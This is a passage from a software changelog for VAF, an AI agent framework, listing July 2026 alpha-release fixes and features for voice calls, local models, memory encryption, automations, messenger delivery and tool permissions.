  read-modify-write sequences whose per-file locks only covered a single
  read or write - two concurrent mutations (for example two tasks being
  marked running at once) could interleave and silently drop one side's
  update, observed live as two workflow launches erasing each other's
  registry entry and both slipping past the duplicate guard. All registry
  mutations now serialize through one reentrant in-process lock plus a
  bounded cross-process file lock held for the whole read-modify-write,
  with a best-effort fallback (a stuck lock degrades to the old behavior
  after five seconds rather than wedging a chat turn).
- **The workflow terminal stream no longer freezes the app window.** When a
  workflow step drew a live progress animation (the research agent), every
  animation frame line was forwarded to the Web UI as its own event -
  hundreds per second, full of raw ANSI color codes - until the page froze
  and the WebSocket dropped (live incident). The mirror now enforces ticker
  semantics at the emit site: ANSI escapes stripped, empty animation frames
  and duplicate redraws dropped, and a hard rate cap with an honest
  "[... N lines skipped]" marker. The real terminal still shows everything.
- **`vaf prompt` works in local mode now.** Both scripting lanes
  (`vaf prompt` and the `vaf run prompt` alias) never loaded the local
  model, so every local-mode invocation returned an empty answer - the
  same bug class as the library-facade fix below, found by pre-push smoke
  testing and verified live against real hardware (model load, NDJSON
  stream, server reused by the running app afterwards).
- **Workflow steps run the sandbox under the calling user's scope.** The
  workflow engine's own tool-argument injection (a deliberate narrower
  copy of the agent dispatcher) did not cover the sandbox tool; its
  per-user container work directories now key on the user in workflow
  runs too, and a CI guard pins the engine copy's coverage.
- **Embedding a local model actually works now.** The documented library
  quickstart with the local provider silently returned an empty string: the
  facade never loaded the model, so the turn aborted before generation. The
  facade now downloads/starts (or reuses) the one local llama server on
  first use, exactly like the CLI does. Also corrected in the embedding
  guide: the real location of the trust store (the platform config dir, not
  the VAF home dir) and the fact that the "system" permission level bypasses
  the confirmation gate rather than triggering it.
- **Documentation corrections across the developer docs**, each verified
  against the code: the embedding guide now names PySide6 (not PyQt6) in
  the desktop extra and includes the `veyllo` provider; the memory doc no
  longer claims "all memory content" is encrypted at rest (embedding
  vectors and titles/tags metadata are not - the encryption section
  spells out exactly what is and is not); the contributing guide's lint
  and format instructions now match what CI actually gates on instead of
  commands that would reformat 480 files; the architecture doc reconciles
  the "stable surface" promise with the alpha status and links the
  backward-compatibility rules; the Web UI flow doc's log-directory
  resolution order matches the code; the tools guide recommends native
  MCP server registration over the raw low-level tool, and its FAQ now
  covers all three tool lanes (in-tree, update-surviving `custom_tools/`,
  pip entry points); the docs index describes server mode correctly and
  lists three previously missing pages; the config reference gains rows
  for `anthropic_prompt_cache`, `anthropic_thinking`, and the
  `ux_auto_open_*` keys.
- **Voice-profile enrollment works on fresh installs.** Setting up a voice
  profile answered "I could not hear speech" on every round of a clean
  install while the microphone was fine: the speaker-identification engine
  (sherpa-onnx) was never a declared dependency - it is in requirements
  now (hash-pinned lock refreshed) and in the `speech` extra. Two more
  layers of the same incident: the voice-activity model is now downloaded
  by the VAD path itself (the first enrollment round used to fail on a
  missing model file even with the engine installed), and an engine
  failure is spoken as its own message ("the voice-profile engine is not
  available - this is not about your voice") instead of sending the user
  into a speak-louder loop. The microphone WAV converter is also unified
  into one shared implementation that writes the recording's actual sample
  rate into the header (older WebKit builds ignore the requested 16 kHz
  and would have produced files whose header lied about the audio).

## [0.1.0a14] - 2026-07-16

### Fixed
- **The a12 updater self-heal never actually fired - fixed for real.** The
  live verification on a Mac caught it: the updater's git wrapper strips
  its output, the dirty-line parser read paths at a fixed offset, and the
  lockfile churn was misread as a real user edit - so updates kept
  aborting despite the a12 fix. The parser is position-independent now,
  the restore uses exact paths, and the test suite gained an end-to-end
  test through a real git repository (the fixture shape that would have
  caught this). Stuck installs still need the one-time
  `git checkout -- web/package-lock.json` before their old updater can
  reach this version.

## [0.1.0a13] - 2026-07-16

No functional changes: a verification release. Updating a12 to a13
exercises the fixed updater end to end on a real install - the npm
lockfile self-churn restore, the forced tag fetch and the renormalized
line endings must carry an update through without any manual step.

## [0.1.0a12] - 2026-07-16

### Fixed
- **`vaf update` can no longer deadlock itself.** Three causes found on a
  Mac that sat on a7 while four newer releases existed: (1) the updater's
  own npm step (and the first-run frontend install) rewrote
  `web/package-lock.json`, and the dirty-tree pre-check then refused every
  future update - npm runs `ci` now (never modifies the lockfile), and the
  pre-check restores updater-managed files instead of aborting on them;
  real user edits still abort. (2) Release tags that were ever recreated on
  the remote made `git fetch --tags` fail mid-update with a rollback - tags
  are fetched with `--force` now. (3) Two shell scripts were stored with
  Windows line endings despite their `eol=lf` attribute, so a fresh checkout
  started dirty - the repository is renormalized. If your install is
  currently stuck on an old version, run `git checkout -- web/package-lock.json`
  in the VAF folder once, then `vaf update`.

## [0.1.0a11] - 2026-07-16

The voice release: the live call becomes a first-class citizen on local
single-model setups - its own configurable model lane (Gemma 4 E4B as the
recommended voice model), local vision, a real level meter with a noise
gate, owner-approved adaptive voice learning, and a long list of hardening
fixes found in live testing.

### Added
- **Speaker confirmation with a named voice DB.** When speaker identification
  scores a voice as "unsure", VAF now asks the owner to confirm - via the main
  messenger (question + audio segment attached) or, without one, via a card in
  the web chat (audio player, yes/no, optional name). Answering "no, that's
  Peter" stores the voice as a named third-party profile in the per-user voice
  DB, and future utterances by that voice are labeled `[Peter]:` for the agent.
  The owner's own profile is never modified by an answer, named speakers can
  never trigger delegations, at most one question is pending per user, and
  replies on messengers are consumed without starting an agent turn.
- **Recognition test with threshold calibration (Settings > Voice).** Record a
  few seconds and see who the system detects, with score, threshold and
  uncertainty band visualized; admins tune the threshold with a live slider.
  Judging results as correct or wrong feeds a per-user calibration store that
  suggests a threshold from your own voice data. (Owner-confirmed clips
  additionally sharpen the voice profile since the adaptive-learning change
  below.)
- **First-call enrollment offer.** Clicking the call button without a voice
  profile now offers the guided enrollment (with the security rationale) or a
  remembered "call without profile" skip; after a successful setup the call
  starts directly. The voice profile is loaded on connect, and the
  recognition-test verdict flow is click-only: "Who was it then?" with
  Me / Someone else buttons - a name is only typed (optionally) for someone
  else, and every path now feeds the threshold calibration.
- **The voice agent knows when NOT to answer.** The live-call mic is always
  open, so utterances are now gated before they cost anything: side talk from
  other speakers (no agent address) and garbled speech-recognition noise never
  reach the LLM or the speakers - the text still enters the call context so
  the agent knows what happens in the room. For the owner's own side talk the
  model can answer with a silence marker in the same call that would have
  answered anyway (no extra LLM turns, no added latency).
- **Live calls work in local mode by time-sharing the one model.** Without an
  API provider the voice agent now talks to the local llama server directly,
  and the single model is shared instead of doubled: the voice agent has it
  first, and while a delegated task runs for the main agent the call goes
  temporarily mute - dimmed avatar, centered muted-mic badge and a "the model
  is working for the main agent" status, with turns paused on both ends until
  the result is spoken. A call started with no model at all keeps the
  distinct "no model available" state.
- **The voice agent can run its own model.** Settings > Voice (admin) now
  offers three choices for the live call's language model: same as the main
  agent (default, unchanged), a dedicated local model - recommended and
  preset: Gemma 4 E4B, whose spoken German third-party tests rate as
  noticeably more natural than Qwen's - or a separate API provider. With a
  dedicated local model the single llama server swaps models instead of
  running two: the voice model holds it during the call, the main model
  takes it back while a delegated task runs, and a safety belt makes sure a
  main-agent turn never runs on the voice model. The voice model downloads
  on the first call (about 5.4 GB for the default) with the usual progress
  banner.
- **Local vision: the local model can see images itself.** Settings > AI >
  Vision now offers "Local": the llama server is launched with the model's
  vision encoder (mmproj, about 650 MB, downloaded automatically from the
  model's own repo), and image descriptions plus the analyze_image tool run
  fully on-device - no cloud provider needed. Works with the Qwen3.5 default
  models and Gemma 4; the encoder size is budgeted into the VRAM context
  math and per-image context cost is capped. Takes effect on the next model
  start after enabling.
- **Wake word: calling the agent by name always gets an answer.** The live
  call sometimes chose silence when the speaker was not recognized or when
  the agent was addressed directly. An utterance that says the agent's
  persona name (fuzzy-matched, so speech recognition garbling like "Charvis"
  for "Jarvis" still counts) now always engages - for any speaker - and the
  model is told it was addressed and must answer instead of staying silent.
  The security rules are untouched: an unverified voice still cannot trigger
  delegations or get private information. The voice agent also carries its
  persona now: it introduces itself with the configured agent name (Settings >
  Persona) instead of a generic "VAF", and a compact excerpt of the Soul
  keeps it in character on the call.
- **Vision keeps working during a live call, calls load the model without
  the desktop tray, and the agent's bars are real too.** With local vision
  enabled, the dedicated voice model (Gemma 4 E4B can see) now loads its own
  vision projector when it takes the server, so image questions work
  mid-call; auto-downloaded projectors get per-model filenames (Qwen and
  Gemma both ship "mmproj-F16.gguf" - a shared name would have paired the
  wrong projector after a model swap). Starting a call now loads the local
  model directly in the backend instead of relying on the desktop tray's
  activity watchdog - headless/server installs get the self-healing call
  start too. And the gray bars while the agent speaks now show the agent's
  actual output level (shared analyser with the avatar's eye pulse) instead
  of an animation.
- **The call bar waveform is a real level meter now, with a draggable noise
  gate.** The red bars during a live call show your actual microphone
  amplitude (same mechanism as the recognition test) instead of a random
  animation - muting flattens them naturally. A slider line sits inline in
  the meter, exactly on the color boundary: everything left of it is gray
  and IGNORED (not recorded), only audio that swings past it is red and
  processed. Drag the line (it lights up on hover, chevron handles, with an
  inline explanation below the bar) to tune out background noise; the
  setting persists and takes effect live, mid-call. Also fixed on the way:
  the call UI re-rendered on every animation frame while speaking (the
  voice-activity loop wrote the store per frame), which made the whole call
  feel laggy - state now only updates on real speaker transitions, and the
  meter keeps one audio pipeline for the whole call.
- **The live call follows your spoken language.** Speak Turkish and the
  agent answers in Turkish with the Turkish voice - per turn, whenever the
  language is installed in the text-to-speech stack (cloud voices count as
  multilingual; never a surprise download mid-call). The call's base
  language now also honors the configured default language instead of only
  the browser locale, and the "is that your voice?" confirmation card is a
  centered dialog now instead of a top bar.
- **Voice delegations are marked in the chat.** A task the voice agent hands
  to the main agent now renders as its own message: a red-ringed bubble with
  a soft glow and a "voice agent" tag next to the timestamp, instead of
  looking like a typed user message. The tag is persisted with the session,
  so the styling survives reloads. The delegation prompt rule is also a
  blanket one now - every request that needs a tool, live data or an action
  goes to the main agent (verified against the local model: weather, mail
  and news requests delegate; clock questions and small talk do not).

### Fixed
- **Confirming "yes, that was my voice" now actually teaches the system your
  voice.** Answering the confirmation question (web card or main messenger)
  previously only relabeled the segment; now the confirmed segment flows
  into your voice profile as an adaptive sample - with guardrails: a
  similarity floor rejects noise segments, at most ten adaptive samples
  count (oldest age out), the original enrollment keeps 70 percent of the
  weight, and re-enrolling resets everything. Authorization still never
  comes from audio: only your authenticated answer can trigger a profile
  write (kill switch: `speaker_id_adaptive_enabled`). The voice agent also
  remembers twice as much of the call now - a slicing bug fed the model
  only the last 4 exchanges instead of the stored 8.
- **The call bar keeps one size, and the workflow terminal stops flooding
  the page.** The live-call bar no longer jumps 44 pixels wider when no
  stop button is shown (the button slot stays reserved during a call), and
  the workflow window's terminal caps every output entry at 500 characters
  (a single sub-agent output block could be tens of kilobytes; hundreds of
  those made the whole page lag - full outputs remain in the logs).
- **Three live-call bugs on local single-model setups.** Quitting the tray
  now really stops the llama server: after a model swap the running server
  belonged to a helper, and the quit path only looked at its own stale
  process handle, so the model survived until `vaf stop`. A live call is
  pinned to the chat it started in: switching chats mid-call no longer
  routes turns, delegation bubbles or the spoken result into the newly
  opened chat. And sub-agents are safe from the voice model swap: while a
  sub-agent computes on the one local model, the server itself now reports
  the call busy (the frontend flag alone dropped too early once the main
  turn ended) and no model swap can start - a voice turn during a sub-agent
  run used to swap the model out mid-inference and crash the sub-agent. The
  call window shows "background task running" during that window and heals
  afterwards. The same protection covers ALL main-lane work now: chat
  generations and running workflows also mute the call on single-model
  setups, not only voice-delegated tasks (a workflow's document generation
  could otherwise be swap-interrupted mid-write).
- **The Telegram bot token no longer leaks into terminal and log files.**
  The Telegram Bot API carries the token in the request URL, and the HTTP
  client's default INFO logging printed that URL on every polling tick -
  into the console and the log files. Request-URL logging is silenced now
  (warnings and errors still come through). If you ever copied terminal
  output containing `api.telegram.org/bot...`, revoke the token via
  `@BotFather` and set the new one in Settings.
- **Local voice turns answer instead of thinking.** A local reasoning model
  (Qwen) burned its entire voice token budget on internal reasoning: the turn
  ended with nothing to speak, no delegation was created, and the code then
  wrongly spoke the "one moment" acknowledgment - a promise with nothing
  behind it. Voice calls now disable thinking on the local server
  (runtime-verified: the same question answers in one sentence instead of
  timing out mid-thought), a reasoning-only reply degrades to the "please
  repeat" nudge, and the acknowledgment is only spoken when a delegation
  actually survived. The acknowledgment itself is now short ("Moment.",
  "One moment.", rotating variants in ten languages) instead of one fixed
  sentence, and the voice agent knows the user's current local date and time,
  so clock questions are answered directly instead of being delegated. The
  delegation instruction is also phrased capability-first with a worked
  example now: a small model read "you cannot use tools" as a reason to
  refuse real work ("I have no tools") instead of delegating it.
- **Starting a live call now loads the local model.** The call button only
  probed for a running model and opened a dead call when it was not loaded
  yet (a chat message was needed to trigger the load). Call start now feeds
  the same activity trigger a chat message feeds, the window shows "loading
  the model" instead of the muted-mic state, and the call comes alive by
  itself (greeting included) once the model is up.
- **web_search no longer claims the web is down when a filtered search finds
  nothing.** With a source filter (trusted sources or smart intent) that had
  zero hits, the internal-memory fallback silently prevented the retry
  without the filter, and a hard-coded banner told the model "the web
  providers are unreachable" on a healthy network - which the model repeated
  to the user. The plain query is now always retried on the real web before
  memory snippets are accepted, and the fallback banner only claims an
  outage when providers actually errored (including the recorded errors);
  otherwise it says the search found nothing.
- **Natural questions now find memories by name.** "Kannst du dich noch an
  Kai erinnern?" returned nothing while a bare "Kai" search hit - filler
  words diluted the lexical score of the one signal word. Query tokens are
  now filtered against per-language stopword lists (maintained in the
  vocabulary book for reuse), and the lexical tokenizer finally keeps
  umlauts, so German words and names like "Müller" are matchable at all.
- **Memory chunk text and the profile cache are now encrypted at rest.** Chunk
  texts (what RAG actually reads) are AES-256-GCM encrypted in place and
  decrypted on read; a startup migration encrypts existing rows, removes the
  unencrypted content previews from memory metadata and neutralizes
  content-derived titles of learned facts. The on-disk user-profile prompt
  cache is encrypted the same way. Docs now state the residual risk honestly:
  embedding vectors stay unencrypted by necessity and are practically
  invertible, so full-disk encryption remains the recommended complement.
- **Memory chunk rows are now row-level-security protected, and the encryption
  key is never silently replaced.** Chunks (the searchable text and embedding
  vectors the RAG actually reads) now carry their own owner scope and the same
  fail-closed forced RLS policy as the parent memories table, stamped at ingest
  and backfilled by a startup migration. A present but corrupt
  `memory_encryption_key` is now a hard startup error instead of being silently
  regenerated, which would have permanently orphaned all encrypted memories.
- **Memory learning produces higher-quality facts.** The extraction prompt now
  enforces self-contained facts (subjects named explicitly instead of "the
  patent"), absolute dating of drifting snapshot facts ("as of {date}"), and
  excludes short-lived conversation state; model-independent gates between
  parse and ingest add length bounds, junk-marker rejection, a per-run cap and
  a near-duplicate check, so a weak model can no longer flood the memory store.
- **Spoken voice-agent replies are capped at a sentence boundary.** A model
  derailed by garbled input could fill its whole token budget with a monologue
  (minutes of TTS); replies are now cut in code, and the prompt tells the
  agent to ask for a repeat instead of guessing at garbled transcripts.
- **Veyllo no longer 400s mid-task after a text-recovered tool call.** When a model
  leaks a tool call as text (deepseek-v4 does intermittently) or a stream loses the
  id, VAF must mint a tool_call id itself; those ids now carry a recognizable
  `call_synth_` prefix (also fixing an id collision when two recoveries happened
  within the same second), and for Veyllo such exchanges are folded into plain-text
  context before sending instead of being replayed structurally (the gateway only
  accepts ids it issued itself). Tasks that previously died with a visible API
  error (e.g. mail checks delegated from a live voice call) now complete.
- **Host-speaker TTS is now opt-in per agent (fail-closed).** With TTS enabled, every
  background turn (web/Telegram/WhatsApp/Discord queue, automations, proactive thinking
  runs, `vaf run -p`, the gateway) used to synthesize and play the answer, a thinking
  filler, and the answer chime on the server machine's speakers, where nobody is
  listening. Agents now carry a `host_audio` construction flag; only the interactive
  CLI sets it. Browser TTS (Read Aloud, auto-speak) is a separate lane and is
  unchanged.

### Added
- **Cloud voice providers: ElevenLabs and OpenAI for speech output and speech input.**
  Settings > Voice gains an admin-only Voice provider section: the TTS and STT
  providers are selectable independently (Local Docker remains the default), with
  per-provider voice and model fields and a new admin-only, read-redacted
  `api_key_elevenlabs` (the OpenAI lane reuses `api_key_openai`). The provider lane
  never breaks a turn: quota, rate-limit and network errors degrade to the local
  engine. The WebSocket audio contract is unchanged (clients still receive WAV),
  Telegram/WhatsApp voice notes honor the provider selection (ElevenLabs answers
  voice replies natively as OGG/Opus), the CLI microphone uses the selected STT
  provider instead of Google's free Web Speech API when one is configured, and the
  local speech containers are only required for the local lane. All speech HTTP
  now goes through a shared client (`vaf/core/speech_client.py`, CI-guarded), and
  the non-admin write hole on the global `stt_enabled` toggle is closed.
  The ElevenLabs model and voice pickers are populated live via an admin-only
  backend proxy (`/api/voice/elevenlabs/*`; the key stays server-side, responses
  cached, hardcoded fallback when unreachable). OpenAI catalogs are current as of
  2026-07: 13 TTS voices (`ballad`, `verse`, `marin`, `cedar` on `gpt-4o-mini-tts`
  only), input capped at 4096 characters, and `verbose_json` language detection
  restricted to `whisper-1`.
- **New tool: schedule_reminder - persistent one-shot reminders without an agent run.**
  The daily calendar check was designed to create one-off reminder automations, but
  create_automation is deliberately stripped from automation runs (runaway guard) -
  the agent silently fell back to set_timer, which is in-memory only and anchored to
  a session via the process-global fallback: reminders from background runs died on
  restart or landed in the wrong chat. A reminder is now stored DATA: the scheduler
  delivers the stored message verbatim at fire_at on the user's main messenger (Web
  UI notification fallback), with no agent run and no tools - which is why the narrow
  lane is safe where create_automation is not. Per-user scoped, bounded (pending cap,
  14-day horizon, 6-hour delivery grace after downtime with honest missed
  notifications), cancellable, excluded from thinking runs (propose-only). The
  calendar-check prompt (default and the existing stored automation) now teaches
  schedule_reminder; the calendar doc no longer claims create_automation is allowed
  inside the run.
- **New tool: send_to_user - channel-agnostic delivery to the user's main messenger.**
  Workflows, automations and the agent previously had to pick a platform tool
  (send_telegram, send_discord, ...) themselves, which froze the platform into stored
  automation definitions and produced wrong deliveries for non-Telegram users. The new
  tool wraps the one canonical router (send_to_main_messenger): the platform is
  resolved at RUN time from the user's main_messenger, a produced file is attached
  best-effort, and when no messenger is reachable the content falls back to a Web UI
  notification instead of being dropped. Switching main_messenger now retargets every
  existing automation automatically. Per-channel send tools remain for explicit
  requests ("send it via Telegram"). The tool joins every send-tool registry copy
  (thinking-mode strip set, agent/engine scope injection, router pinning, workflow
  project-path resolution for file_path) and stays out of the front-office allow-list
  by design. The channel model (rule vs adapter, extension checklist) is documented in
  docs/integrations/CONNECTIONS.md.
- **New built-in workflow: YouTube Summary.** Summarizes a YouTube video from its own
  captions: yt-dlp runs inside the Docker sandbox (installed per run - no host
  installs, no confirmation cascade) and fetches the caption track via ONE metadata
  call plus the signed caption URL (json3) - per-language subtitle file downloads
  turned out to be far more rate-limited and burned a live run in 429s while the
  captions existed; the robust method was discovered by the coder sub-agent
  improvising after that failure and is now the workflow's own. A validated
  generation step writes the Markdown summary into the chat workspace and is
  explicitly forbidden from fetching content itself (an agentic coder otherwise
  spends minutes re-hunting the transcript on a failure marker). Videos without
  captions (or a momentary rate limit) produce an honest note instead of an invented
  summary. Composed from a live session where the agent built this lane ad-hoc over
  confirmed host commands.
- **analyze_image can inspect images from the chat workspace (`image_path`).** The vision
  tool only accepted user attachments, so an agent that had just produced a chart could
  not quality-check it and spiraled through header-parsing and OCR detours instead
  (observed live). It now also takes a path to an image file inside the chat's own
  workspace - and only there: paths outside the workspace are refused, so the vision
  model can never be used to describe foreign files.
- **python_sandbox can deliver the files it produces (`export_files`).** Binary
  artifacts had no scalable path out of the sandbox: the base64-through-context detour
  truncated anything beyond the model's output budget (a ~400KB chart arrived as 2.5KB
  of corrupt PNG). Code can now write files to relative paths and declare them in
  `export_files`; they are copied out of the container into the chat workspace after a
  successful run (before the scratch dir is removed), show up in the UI file browser,
  and never pass through the model's context. Only sandbox scratch paths can be named;
  the destination is always the chat's own workspace. Works with both the persistent
  and the ephemeral sandbox container.
- **The main agent can now save files directly with `write_file`.** Saving a single
  finished artifact (an SVG, an HTML page, a text file) previously required guessing
  between unrelated tools, and the sandbox's own guidance pointed at `write_file` - a
  tool the main agent did not have (it was sub-agent-only), so following the
  instruction produced "Unknown tool". `write_file` is now registered to the main
  agent: relative paths land in the current chat's workspace, explicit absolute paths
  are honored (VAF's own directory and system locations stay protected), non-admin
  (remote) users are jailed to their own `VAF_Projects` area, and the Web UI file
  notifications are attributed to the calling chat session. Background thinking runs
  (propose-only) deliberately do not get the tool, and the write no longer triggers a
  confirmation prompt (the plan gate still applies, consistent with document_writer).

### Changed
- **The agent can now author full-power workflows itself.** create_agent_workflow's
  engine and save path always supported multi-parameter steps, but the schema the
  model sees never advertised them - an agent-created workflow could not express a
  sandbox step with pip packages or exported artifacts. The step schema now documents
  `args` (with python_sandbox packages/export_files and write_file examples), inline
  `{variable|fallback}` defaults for saved workflows, and the brace-safety rule for
  embedded Python code (a brace block containing a dot is a variable lookup and breaks
  the run). The validation guidance also no longer reads as run_temp-only: the
  validate flag works in saved workflows too, and the builder now tells the agent to
  flag deliverable steps in create mode as well.

### Fixed
- **The last platform-hardwired prompt surfaces are channel-agnostic.** The librarian's
  found-one-file hint said "To send via Telegram" regardless of the user's messenger,
  the channel-capabilities prompt picked its send tool via a hardcoded ternary that
  defaulted to send_telegram (CLI sessions now get send_to_user), the ask-once guidance
  now teaches send_to_user for delivery, and the delegation send-success heuristic no
  longer contains bare platform names - which also fixes a latent false positive
  ("Failed to send Telegram message" counted as a successful send). The front-office
  owner-notification mapping gains its missing slack line.
- **The dead 'email' main_messenger value is gone.** update_user_identity accepted
  main_messenger="email", but the identity store heals it to None on every read and the
  delivery router never dispatches e-mail - the value could be stored yet never worked.
  Removed from the tool enum, both validators and the front-office mapping; the channel
  registry drift guard now rejects any value outside KNOWN_CHANNELS.
- **send_discord can attach documents.** The core Discord sender supported file uploads
  all along; only the tool schema hid them, so agents fell back to other channels for
  files. send_discord now accepts file_path with the same path validation and result
  phrasing as send_telegram.
- **Automations no longer get registered twice in the scheduler.** The create_automation
  tool auto-started the scheduler on its own manager instance (whose running-flag was
  False even while the process scheduler ran); since the schedule registry is
  module-global, every job was registered a second time and a second loop thread
  started - each task then triggered twice on every firing, with only the run lock
  preventing double execution. The tool now goes through the process-wide
  ensure_scheduler_started helper, and start_scheduler itself refuses to run on a
  non-singleton manager instance (defense in depth).
- **Background-run identity no longer leaks between concurrent runs.** ask_user's
  automation-handoff branch, thinking/automation tool registration and dispatch
  injection gated on process-wide env vars (VAF_IN_AUTOMATION / VAF_THINKING_MODE),
  which are shared across threads: while a scheduled automation was running, a
  concurrent thinking run's question was misrouted into an automation handoff
  bundle (three occurrences in the 07:00 window), which later steered a user reply
  into unintended actions. Agents now carry a per-instance run kind stamped at
  construction (thinking / automation / chat); env remains only a fallback for
  embedders. Handoff bundles are additionally data-minimized: text-only capped
  snapshots, and resolved bundles drop their history entirely.
- **Replies to background questions no longer trigger unconditional task continuation.**
  The reply-pickup note asserted "CONTINUE the task now" whenever a handoff bundle was
  linked, without validating the bundle and without a decline or ambiguity lane - a
  mislabeled, finding-less bundle framed a plain "nein bitte nicht" as an automation
  continuation and the agent mutated an automation and attempted file deletion.
  Pickup now validates the bundle (automation source + curated findings), degrades to
  a plain-question note otherwise, and every lane is reply-conditional: clear
  agreement continues, a decline changes nothing, an ambiguous reply gets exactly one
  confirming question before any action. Each pickup writes a [REPLY_CTX] audit line.
- **Two confirmation gates stop unconfirmed actions around background questions.**
  (a) While a turn handles the user's reply to a tracked background question, stored-state
  mutations (automation create/update/delete, workflow/tool builders) and destructive
  sub-agent delegation are blocked with a confirm-style result unless the reply is a
  clear affirmative - the agent acknowledges and asks one confirming question instead
  (live incident: a misread "nein bitte nicht" mutated an automation and delegated a
  file deletion). (c) Once the agent's own reply asked the user a blocking question,
  background drain turns deliver results but cannot launch new write-level tools or
  delegations until the user answers; the drain's retry instruction becomes a status
  report meanwhile (live incident: deletion was re-delegated twice AFTER the agent had
  asked "Soll ich die Datei jetzt direkt loeschen?"). Kill-switches:
  proactive_reply_mutation_gate_enabled, ask_first_drain_gate_enabled.
- **Sub-agent result summaries can no longer leak chain-of-thought to messengers.**
  The result drain hand-copied a shorter sanitizer chain than the normal reply path
  and built its text from the raw stream buffer - 1034 characters of untagged English
  deliberation reached the user on Telegram. All messenger sends (normal headless path
  and drain) now share one sanitizer chain including a conservative, language-agnostic
  guard against untagged chain-of-thought prefixes; the drain summary is based on the
  reasoning-stripped chat_step return value, and an empty-after-sanitize summary falls
  back to a deterministic localized result excerpt instead of a noise placeholder.
- **The librarian refuses deletion tasks honestly instead of answering with folder
  statistics.** The librarian has no delete capability, but its filesystem-map fast
  path keyword-matched 'document' inside a task's PATH ('/home/.../Documents/...')
  and answered four delete/verify tasks with canned Documents statistics - neither
  doing nor refusing anything, which fueled the caller's retries. Destructive tasks
  (destructive verb governing a file/folder/path target, DE+EN, per sentence) are now
  refused before any fast path with an explicit capability statement; the map's quick
  answers match intent words with word boundaries after stripping paths and filenames
  ('mov' no longer matches 'remove', 'doc' no longer matches 'docker'), and the tool
  description tells the delegating agent up front that deletion is impossible.
- **Automation timeouts no longer deliver half results twice.** The prompt-run bound
  (previously 180s - unrealistic for real tasks) ignored the timeout sentinel: the
  half-streamed text became the "result", was wrapped into a junk output file and
  pushed, while the abandoned worker finished minutes later and delivered again
  (observed twice live: double message, double attachment). The default is now 600s,
  the sentinel is evaluated, and on timeout the runner waits a bounded grace window
  for the abandoned worker - both live cases would have recovered into one normal,
  complete delivery. Only past the grace does the user get one honest timeout note:
  no partial result, no file wrap, status error.
- **Generated automations no longer message the user raw tool output.** The automation
  workflow generator wrote send steps like "here is the data: {search_results} - please
  summarize" - but send steps are deterministic and deliver their arguments verbatim,
  so the user received a raw search-result dump with a dangling instruction, and the
  HTML report the same automation produced was never attached. The generator now
  teaches the channel-agnostic delivery step (send_to_user incl. file_path attachment),
  that send/write steps are verbatim (produce the final text in a CONTENT_ONLY step
  first), and that a platform tool must never be hardwired; its canonical example
  summarizes before sending and attaches the produced file. The calendar-check prompt
  teaches the same delivery step instead of enumerating platform tools.
- **Automation results are no longer delivered twice, and the Web UI no longer shows
  tool chatter as a saved file.** When an automation already delivered in-run via a
  send tool, the post-run pipeline additionally pushed the run summary to the
  messenger (two messages per run); it now skips the messenger push on a confirmed
  in-run delivery, in BOTH lanes: workflow-based (send step result) and prompt-based
  (send-tool success in the agent history - live incident: the daily calendar check
  messaged the user twice). The history check also recognizes the end-of-turn squash
  form: chat_step consolidates tool results into one "[Context: tools used this turn]"
  system note, which is the only shape left by the time the post-run delivery decision
  runs (live: a real send was missed and the user got the push on top). Detection is
  conservative: a failed or unclear send keeps the push (a duplicate beats a lost
  message). The "saved file" line in the Web UI
  result showed the raw last-step result string (live: "Gespeichert: Message sent to
  the user via Telegram.") - it now appears only when the last step's output actually
  is a file on disk.
- **Router-delivered messenger messages now leave a trace in the channel session.**
  The per-platform send tools record their own sends, but the canonical router path
  (automation result push, send_to_user) delivered without writing to the channel
  session history or message store - so when the user replied to such a message, the
  channel main agent had never seen it and confabulated (live incident: the agent
  could not know which "Timer" the user meant). Successful router sends are now
  mirrored into the channel session (and, where the bridge does not record outbound
  itself, the channel message store). Thinking-mode deliveries opt out: tracked
  requests are reconstructed scope-keyed at reply time and would appear twice.
- **Workflow runs open the Workflow Runtime panel again in TLS setups.** The `@workflow`
  subprocess posted its UI events (workflow_start/update/done, terminal lines) to a
  hardcoded plain-HTTP 127.0.0.1:8001 - with local_network_tls_enabled that port speaks
  HTTPS, every event died silently, and the frontend (never learning a workflow was
  running) showed the generic SubAgent window instead of the Workflow Runtime panel.
  Subprocess senders now resolve the backend through a shared TLS-aware helper
  (internal plain-HTTP port 8005 when TLS is on); the vaf-run terminal's
  heartbeat/health probes had the same blindness and use it too.
- **`@workflow` runs no longer fail with "Tool not found" for sandbox steps.** The
  `@workflow` CLI subprocess, the in-chat executor and the run_temp overlay each
  hand-maintained their own copy of the workflow tool set, and the copies had drifted -
  the subprocess lacked python_sandbox entirely, so a template using it failed its
  first step. All runners now build from one shared list, and a test enforces that
  every tool named by any built-in template is constructible headless. The workflow
  variable extractor also no longer mistakes URLs for file paths (a YouTube link
  became the output filename "//www.youtube.com").
- **A chat's system prompt can no longer advertise another chat's workspace.** With
  parallel main workers, the "this chat's workspace" line and the document writer's
  output folder were resolved through a process-global session pointer that belongs to
  whichever chat touched it last - a fresh chat was told its workspace is the previous
  chat's folder and dutifully saved its deliverable there. Session-derived paths now
  always key on the chat's own session id. The session-workspace anchor
  (session.project_path) is also written by one shared setter on BOTH notification
  paths - previously only files from subprocess sub-agents anchored it, so chats whose
  files were written in-process never got the workspace context note - and the runner
  derives the workspace deterministically when the anchor is missing but the folder
  exists on disk.
- **Deliverables are steered into the chat workspace instead of scattering across the
  filesystem.** A finished artifact could end up in the VAF_Projects root, where the UI
  file browser (the only file access remote/LAN clients have) never shows it. The
  session-workspace context now states that final outputs belong in the workspace,
  write_file flags successful writes that land outside it in the same turn, the coder
  is taught the binary lane (render in the sandbox, save via content_base64) instead of
  writing script source into image-named files, and the built-in "Research & Code"
  workflow declares that it produces text code and cannot emit binary files.
- **The machine owner is no longer locked out of write_file.** The per-user write jail
  treated only an EMPTY user scope as admin, but a logged-in owner session carries the
  admin's real UUID - the owner got "Access denied: outside your own data" on their own
  VAF_Projects folder (observed live). Admin detection now mirrors the librarian jail:
  no scope OR the configured local_admin_scope_id means full access.
- **write_file can now save binary files.** Rendering an image had no supported path:
  write_file only took text, so a sandbox-rendered PNG had to detour through confirmed
  host shell commands (including a host pip install). write_file now accepts
  content_base64 for binary data - render in python_sandbox, print the file as base64,
  save it with write_file; the sandbox's persistence guard message documents the lane.
- **Tool argument errors no longer misreport enum violations as type errors.** A valid
  string that violated an enum (e.g. a task status) was reported as "expects string,
  got str", which a model cannot act on; non-type failures now surface jsonschema's own
  message ("'x' is not one of [...]"), and the reactive know-how lane also recognizes
  "[ERROR]"/"Access denied" shaped failures.
